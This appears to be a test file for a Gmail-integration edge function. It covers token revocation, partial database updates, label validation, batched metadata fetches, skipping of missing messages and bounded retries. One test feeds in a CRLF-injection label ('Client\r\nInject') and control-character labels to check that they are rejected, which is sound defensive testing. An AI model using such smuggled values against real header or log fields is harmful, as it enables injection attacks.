      await store.upsertTokenRow({
        user_id: uid,
        provider: 'gmail',
        access_token_encrypted: await encryptToken(`ya29.${uid}`, env.encryptionKey),
        refresh_token_encrypted: await encryptToken(`1//${uid}`, env.encryptionKey),
        expires_at: new Date(nowMs + 3_000_000).toISOString(),
        scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
      });
    }

    // 1. Unrelated Google 429 rate limit must NOT delete User A's token or mark error
    const rateLimitFetch = vi.fn(async () => {
      return new Response(
        JSON.stringify({ error: { message: 'User-rate limit exceeded' } }),
        { status: 429 }
      );
    });
    const rateRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listLabels' }),
      }),
      { env, auth, store, fetchImpl: rateLimitFetch, now: () => nowMs }
    );
    expect(rateRes.status).toBe(429);
    expect(await store.getTokenRow('user-a', 'gmail')).not.toBeNull();
    expect((await store.getConnection('user-a', 'gmail'))?.status).toBe(
      'connected'
    );

    // 2. Mid-session Google HTTP 401 deletes only User A's token & sets User A connection error
    const revokedFetch = vi.fn(async () => {
      return new Response(
        JSON.stringify({ error: { message: 'Invalid Credentials' } }),
        { status: 401 }
      );
    });
    const revokedRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: revokedFetch, now: () => nowMs }
    );

    expect(revokedRes.status).toBe(401);
    const revokedJson = (await revokedRes.json()) as {
      error: string;
      reconnectRequired?: boolean;
    };
    expect(revokedJson.reconnectRequired).toBe(true);
    expect(revokedJson.error).toMatch(/reconnect Gmail/i);

    expect(await store.getTokenRow('user-a', 'gmail')).toBeNull();
    expect((await store.getConnection('user-a', 'gmail'))?.status).toBe('error');

    // User B remains completely untouched
    expect(await store.getTokenRow('user-b', 'gmail')).not.toBeNull();
    expect((await store.getConnection('user-b', 'gmail'))?.status).toBe(
      'connected'
    );
  });

  it('uses atomic partial updates in SupabaseIntegrationStore so concurrent updates do not overwrite connected status or email', async () => {
    const dbRow: IntegrationConnectionRow = {
      id: 'conn-1',
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
      selected_label: 'ScopeWise',
      available_labels: ['ScopeWise'],
      granted_scopes: ['https://www.googleapis.com/auth/gmail.readonly'],
      last_checked_at: null,
      error_message: null,
      created_at: '2026-12-07T00:00:00.000Z',
      updated_at: '2026-12-07T00:00:00.000Z',
    };

    const recordedUpdates: Array<Record<string, unknown>> = [];

    const mockSupabase: SupabaseClientLike = {
      auth: {
        async getUser() {
          return { data: { user: { id: 'user-a' } }, error: null };
        },
      },
      from(table: string) {
        if (table !== 'integration_connections') {
          throw new Error(`Unexpected table: ${table}`);
        }
        return {
          update(patch: Record<string, unknown>) {
            recordedUpdates.push(patch);
            const filters: Record<string, unknown> = {};
            const chain = {
              eq(col: string, val: unknown) {
                filters[col] = val;
                return chain;
              },
              select() {
                return chain;
              },
              async maybeSingle() {
                if (
                  filters.user_id === dbRow.user_id &&
                  filters.provider === dbRow.provider
                ) {
                  Object.assign(dbRow, patch);
                  return { data: { ...dbRow }, error: null };
                }
                return { data: null, error: null };
              },
            };
            return chain;
          },
          upsert() {
            throw new Error('Should not perform full-row upsert when row exists');
          },
        };
      },
    };

    const store = createSupabaseIntegrationStore(mockSupabase);

    await Promise.all([
      store.upsertConnection({
        user_id: 'user-a',
        provider: 'gmail',
        selected_label: 'New Leads',
        available_labels: ['ScopeWise', 'New Leads'],
      }),
      store.upsertConnection({
        user_id: 'user-a',
        provider: 'gmail',
        last_checked_at: '2026-12-07T02:00:00.000Z',
      }),
    ]);

    expect(recordedUpdates).toHaveLength(2);
    expect(recordedUpdates[0]).not.toHaveProperty('status');
    expect(recordedUpdates[0]).not.toHaveProperty('connected_email');
    expect(recordedUpdates[1]).not.toHaveProperty('status');
    expect(recordedUpdates[1]).not.toHaveProperty('selected_label');

    expect(dbRow.status).toBe('connected');
    expect(dbRow.connected_email).toBe('alice@studio.test');
    expect(dbRow.selected_label).toBe('New Leads');
    expect(dbRow.last_checked_at).toBe('2026-12-07T02:00:00.000Z');
  });

  it('rejects empty labels and control characters and caps available_labels at 100 entries', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });

    expect(validateLabelName('')).toEqual({
      ok: false,
      error: expect.stringMatching(/between 1 and 60/),
    });
    expect(validateLabelName('Bad\nLabel')).toEqual({
      ok: false,
      error: expect.stringMatching(/control characters/),
    });
    expect(validateLabelName('Bad\u0000Label').ok).toBe(false);

    const badLabelRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'setLabel', label: 'Client\r\nInject' }),
      }),
      { env, auth, store }
    );
    expect(badLabelRes.status).toBe(400);

    const emptyLabelRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'setLabel', label: '   ' }),
      }),
      { env, auth, store }
    );
    expect(emptyLabelRes.status).toBe(400);

    const manyLabels = Array.from(
      { length: 150 },
      (_, idx) => `CustomLabel-${idx}`
    );
    manyLabels.unshift('Ignored\x07ControlLabel');
    const merged = mergeAvailableLabels(manyLabels, 'ScopeWise');
    expect(merged).toHaveLength(MAX_AVAILABLE_LABELS);
    expect(merged.some((l) => l.includes('\x07'))).toBe(false);
  });

  it('limits concurrent Gmail metadata requests to batches of 5', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    const nowMs = 1_700_000_000_000;

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
      selected_label: 'ScopeWise',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.valid', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//valid', env.encryptionKey),
      expires_at: new Date(nowMs + 3_600_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });

    const ids = Array.from({ length: 12 }, (_, i) => `msg_${i + 1}`);
    let inFlightMetadata = 0;
    let maxConcurrentMetadata = 0;

    const batchMockFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({ messages: ids.map((id) => ({ id })) }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages/msg_')) {
        inFlightMetadata += 1;
        maxConcurrentMetadata = Math.max(
          maxConcurrentMetadata,
          inFlightMetadata
        );
        await new Promise((r) => setTimeout(r, 10));
        inFlightMetadata -= 1;
        const msgId = target.split('/messages/')[1].split('?')[0];
        return new Response(
          JSON.stringify({
            id: msgId,
            threadId: `thr_${msgId}`,
            snippet: 'Project request snippet',
            payload: {
              headers: [
                { name: 'Subject', value: `Subject ${msgId}` },
                { name: 'From', value: 'client@example.com' },
              ],
            },
          }),
          { status: 200 }
        );
      }
      return new Response('{}', { status: 404 });
    });

    const res = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: batchMockFetch, now: () => nowMs }
    );

    expect(res.status).toBe(200);
    const json = (await res.json()) as { messages: Array<{ id: string }> };
    expect(json.messages).toHaveLength(12);
    expect(maxConcurrentMetadata).toBeGreaterThan(1);
    expect(maxConcurrentMetadata).toBeLessThanOrEqual(GMAIL_METADATA_BATCH_SIZE);
  });

  it('skips individual 404/410 unavailable messages with partial-results notice and pagination preserved', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    const nowMs = 1_700_000_000_000;

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
      selected_label: 'ScopeWise',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.valid', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//valid', env.encryptionKey),
      expires_at: new Date(nowMs + 3_600_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });

    // 1. One 404 among successful messages (preserves ordering & nextPageToken)
    const one404Fetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({
            messages: [{ id: 'msg_ok_1' }, { id: 'msg_gone_404' }, { id: 'msg_ok_2' }],
            nextPageToken: 'page_next_123',
          }),
          { status: 200 }
        );
      }
      if (target.includes('/messages/msg_gone_404')) {
        return new Response(JSON.stringify({ error: { message: 'Requested entity was not found.' } }), {
          status: 404,
        });
      }
      if (target.includes('/messages/msg_ok_')) {
        const msgId = target.split('/messages/')[1].split('?')[0];
        return new Response(
          JSON.stringify({
            id: msgId,
            threadId: `thr_${msgId}`,
            snippet: 'Client scope',
            payload: {
              headers: [
                { name: 'Subject', value: `Subject ${msgId}` },
                { name: 'From', value: 'client@example.com' },
              ],
            },
          }),
          { status: 200 }
        );
      }
      return new Response('{}', { status: 404 });
    });

    const one404Res = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: one404Fetch, now: () => nowMs, retryDelayMs: 1 }
    );

    expect(one404Res.status).toBe(200);
    const one404Json = (await one404Res.json()) as {
      messages: Array<{ id: string }>;
      nextPageToken: string | null;
      notice: string | null;
    };
    expect(one404Json.messages.map((m) => m.id)).toEqual(['msg_ok_1', 'msg_ok_2']);
    expect(one404Json.nextPageToken).toBe('page_next_123');
    expect(one404Json.notice).toBe(
      '1 unavailable email could not be loaded and was skipped.'
    );

    // 2. Multiple unavailable messages (404 + 410) combined with missing-label fallback notice
    const multiUnavailableFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'INBOX', name: 'INBOX' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({
            messages: [
              { id: 'msg_ok_a' },
              { id: 'msg_gone_404' },
              { id: 'msg_gone_410' },
              { id: 'msg_ok_b' },
            ],
            nextPageToken: 'page_next_456',
          }),
          { status: 200 }
        );
      }
      if (target.includes('/messages/msg_gone_404')) {
        return new Response(JSON.stringify({ error: { message: 'Not Found' } }), { status: 404 });
      }
      if (target.includes('/messages/msg_gone_410')) {
        return new Response(JSON.stringify({ error: { message: 'Gone' } }), { status: 410 });
      }
      const msgId = target.split('/messages/')[1].split('?')[0];
      return new Response(
        JSON.stringify({
          id: msgId,
          threadId: `thr_${msgId}`,
          snippet: 'Client scope',
          payload: {
            headers: [
              { name: 'Subject', value: `Subject ${msgId}` },
              { name: 'From', value: 'client@example.com' },
            ],
          },
        }),
        { status: 200 }
      );
    });

    const multiRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: multiUnavailableFetch, now: () => nowMs, retryDelayMs: 1 }
    );

    expect(multiRes.status).toBe(200);
    const multiJson = (await multiRes.json()) as {
      messages: Array<{ id: string }>;
      nextPageToken: string | null;
      fallbackUsed: boolean;
      notice: string | null;
    };
    expect(multiJson.messages.map((m) => m.id)).toEqual(['msg_ok_a', 'msg_ok_b']);
    expect(multiJson.nextPageToken).toBe('page_next_456');
    expect(multiJson.fallbackUsed).toBe(true);
    expect(multiJson.notice).toContain('Showing recent Inbox messages instead');
    expect(multiJson.notice).toContain(
      '2 unavailable emails could not be loaded and were skipped.'
    );
  });

  it('retries transient 5xx and network failures within bounded attempts while preserving concurrency and failing on exhaustion', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    const nowMs = 1_700_000_000_000;

    await store.upsertConnection({
      user_id: 'user-a',
      provider: 'gmail',
      status: 'connected',
      connected_email: 'alice@studio.test',
      selected_label: 'ScopeWise',
    });
    await store.upsertTokenRow({
      user_id: 'user-a',
      provider: 'gmail',
      access_token_encrypted: await encryptToken('ya29.valid', env.encryptionKey),
      refresh_token_encrypted: await encryptToken('1//valid', env.encryptionKey),
      expires_at: new Date(nowMs + 3_600_000).toISOString(),
      scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
    });

    // 1. Transient 500 followed by success + transient network failure followed by success + concurrency <= 5
    const attemptCounts = new Map<string, number>();
    let inFlightMetadata = 0;
    let maxConcurrentMetadata = 0;
    const batchIds = Array.from({ length: 8 }, (_, idx) => `msg_${idx + 1}`);

    const transientRecoveryFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({
            messages: batchIds.map((id) => ({ id })),
            nextPageToken: 'next_page_ok',
          }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages/msg_')) {
        const msgId = target.split('/messages/')[1].split('?')[0];
        const nextAttempt = (attemptCounts.get(msgId) ?? 0) + 1;
        attemptCounts.set(msgId, nextAttempt);

        inFlightMetadata += 1;
        maxConcurrentMetadata = Math.max(maxConcurrentMetadata, inFlightMetadata);
        try {
          await new Promise((r) => setTimeout(r, 5));

          // msg_2 fails once with 500 then succeeds on attempt 2
          if (msgId === 'msg_2' && nextAttempt === 1) {
            return new Response(JSON.stringify({ error: { message: 'Backend Error' } }), {
              status: 500,
            });
          }
          // msg_6 fails twice with network errors then succeeds on attempt 3
          if (msgId === 'msg_6' && nextAttempt <= 2) {
            throw new TypeError('Failed to fetch');
          }

          return new Response(
            JSON.stringify({
              id: msgId,
              threadId: `thr_${msgId}`,
              snippet: 'Client scope',
              payload: {
                headers: [
                  { name: 'Subject', value: `Subject ${msgId}` },
                  { name: 'From', value: 'client@example.com' },
                ],
              },
            }),
            { status: 200 }
          );
        } finally {
          inFlightMetadata -= 1;
        }
      }
      return new Response('{}', { status: 404 });
    });

    const recoveryRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: transientRecoveryFetch, now: () => nowMs, retryDelayMs: 1 }
    );

    expect(recoveryRes.status).toBe(200);
    const recoveryJson = (await recoveryRes.json()) as {
      messages: Array<{ id: string }>;
      nextPageToken: string | null;
      notice: string | null;
    };
    expect(recoveryJson.messages.map((m) => m.id)).toEqual(batchIds);
    expect(recoveryJson.nextPageToken).toBe('next_page_ok');
    expect(recoveryJson.notice).toBeNull();
    expect(attemptCounts.get('msg_2')).toBe(2);
    expect(attemptCounts.get('msg_6')).toBe(3);
    expect(maxConcurrentMetadata).toBeLessThanOrEqual(GMAIL_METADATA_BATCH_SIZE);

    // 2. Persistent 500 after retry exhaustion among healthy messages must NOT skip as unavailable
    let persistent500Attempts = 0;
    const persistent500Fetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({ messages: [{ id: 'msg_ok_1' }, { id: 'msg_fail_500' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/messages/msg_fail_500')) {
        persistent500Attempts += 1;
        return new Response(JSON.stringify({ error: { message: 'Backend Error' } }), {
          status: 500,
        });
      }
      return new Response(
        JSON.stringify({
          id: 'msg_ok_1',
          payload: { headers: [{ name: 'Subject', value: 'Ok' }] },
        }),
        { status: 200 }
      );
    });

    const persistent500Res = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: persistent500Fetch, now: () => nowMs, retryDelayMs: 1 }
    );
    expect(persistent500Res.status).toBe(500);
    expect(persistent500Attempts).toBe(3);

    // 3. Persistent network failure after retry exhaustion among healthy messages must NOT skip as unavailable
    let persistentNetAttempts = 0;
    const persistentNetFetch = vi.fn(async (input: RequestInfo | URL) => {
      const target = String(input);
      if (target.endsWith('/users/me/labels')) {
        return new Response(
          JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/users/me/messages?')) {
        return new Response(
          JSON.stringify({ messages: [{ id: 'msg_ok_1' }, { id: 'msg_fail_net' }] }),
          { status: 200 }
        );
      }
      if (target.includes('/messages/msg_fail_net')) {
        persistentNetAttempts += 1;
        throw new TypeError('Network connection lost');
      }
      return new Response(
        JSON.stringify({
          id: 'msg_ok_1',
          payload: { headers: [{ name: 'Subject', value: 'Ok' }] },
        }),
        { status: 200 }
      );
    });

    const persistentNetRes = await handleGmailMessages(
      new Request('https://example.supabase.co/functions/v1/gmail-messages', {
        method: 'POST',
        headers: {
          Authorization: 'Bearer jwt-user-a',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ action: 'listMessages' }),
      }),
      { env, auth, store, fetchImpl: persistentNetFetch, now: () => nowMs, retryDelayMs: 1 }
    );
    expect(persistentNetRes.status).toBe(500);
    expect(persistentNetAttempts).toBe(3);
  });

  it('propagates 401, 403, and 429 batch fetch errors immediately without retrying or swallowing', async () => {
    const env = await makeTestEnv();
    const store = createInMemoryStore();
    const auth = makeAuthVerifier({ 'jwt-user-a': { id: 'user-a' } });
    const nowMs = 1_700_000_000_000;

    const seedConnectedUser = async () => {
      await store.upsertConnection({
        user_id: 'user-a',
        provider: 'gmail',
        status: 'connected',
        connected_email: 'alice@studio.test',
        selected_label: 'ScopeWise',
      });
      await store.upsertTokenRow({
        user_id: 'user-a',
        provider: 'gmail',
        access_token_encrypted: await encryptToken('ya29.valid', env.encryptionKey),
        refresh_token_encrypted: await encryptToken('1//valid', env.encryptionKey),
        expires_at: new Date(nowMs + 3_600_000).toISOString(),
        scopes: ['openid', 'email', 'https://www.googleapis.com/auth/gmail.readonly'],
      });
    };

    for (const fatalCase of [
      { status: 401, message: 'Invalid Credentials' },
      { status: 403, message: 'Request had insufficient authentication scopes.' },
      { status: 429, message: 'Rate Limit Exceeded' },
    ]) {
      await seedConnectedUser();
      let fatalAttempts = 0;

      const fatalFetch = vi.fn(async (input: RequestInfo | URL) => {
        const target = String(input);
        if (target.endsWith('/users/me/labels')) {
          return new Response(
            JSON.stringify({ labels: [{ id: 'Label_1', name: 'ScopeWise' }] }),
            { status: 200 }
          );
        }
        if (target.includes('/users/me/messages?')) {
          return new Response(
            JSON.stringify({ messages: [{ id: 'msg_ok_1' }, { id: 'msg_fatal' }] }),
            { status: 200 }
          );
        }
        if (target.includes('/messages/msg_fatal')) {
          fatalAttempts += 1;
          return new Response(JSON.stringify({ error: { message: fatalCase.message } }), {
            status: fatalCase.status,
          });
        }
        return new Response(
          JSON.stringify({
            id: 'msg_ok_1',
            payload: { headers: [{ name: 'Subject', value: 'Ok' }] },
          }),
          { status: 200 }
        );
      });

      const res = await handleGmailMessages(
        new Request('https://example.supabase.co/functions/v1/gmail-messages', {
          method: 'POST',
          headers: {
            Authorization: 'Bearer jwt-user-a',
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({ action: 'listMessages' }),
        }),
        { env, auth, store, fetchImpl: fatalFetch, now: () => nowMs, retryDelayMs: 1 }
      );

      expect(res.status).toBe(fatalCase.status);
      expect(fatalAttempts).toBe(1);
    }
  });
});
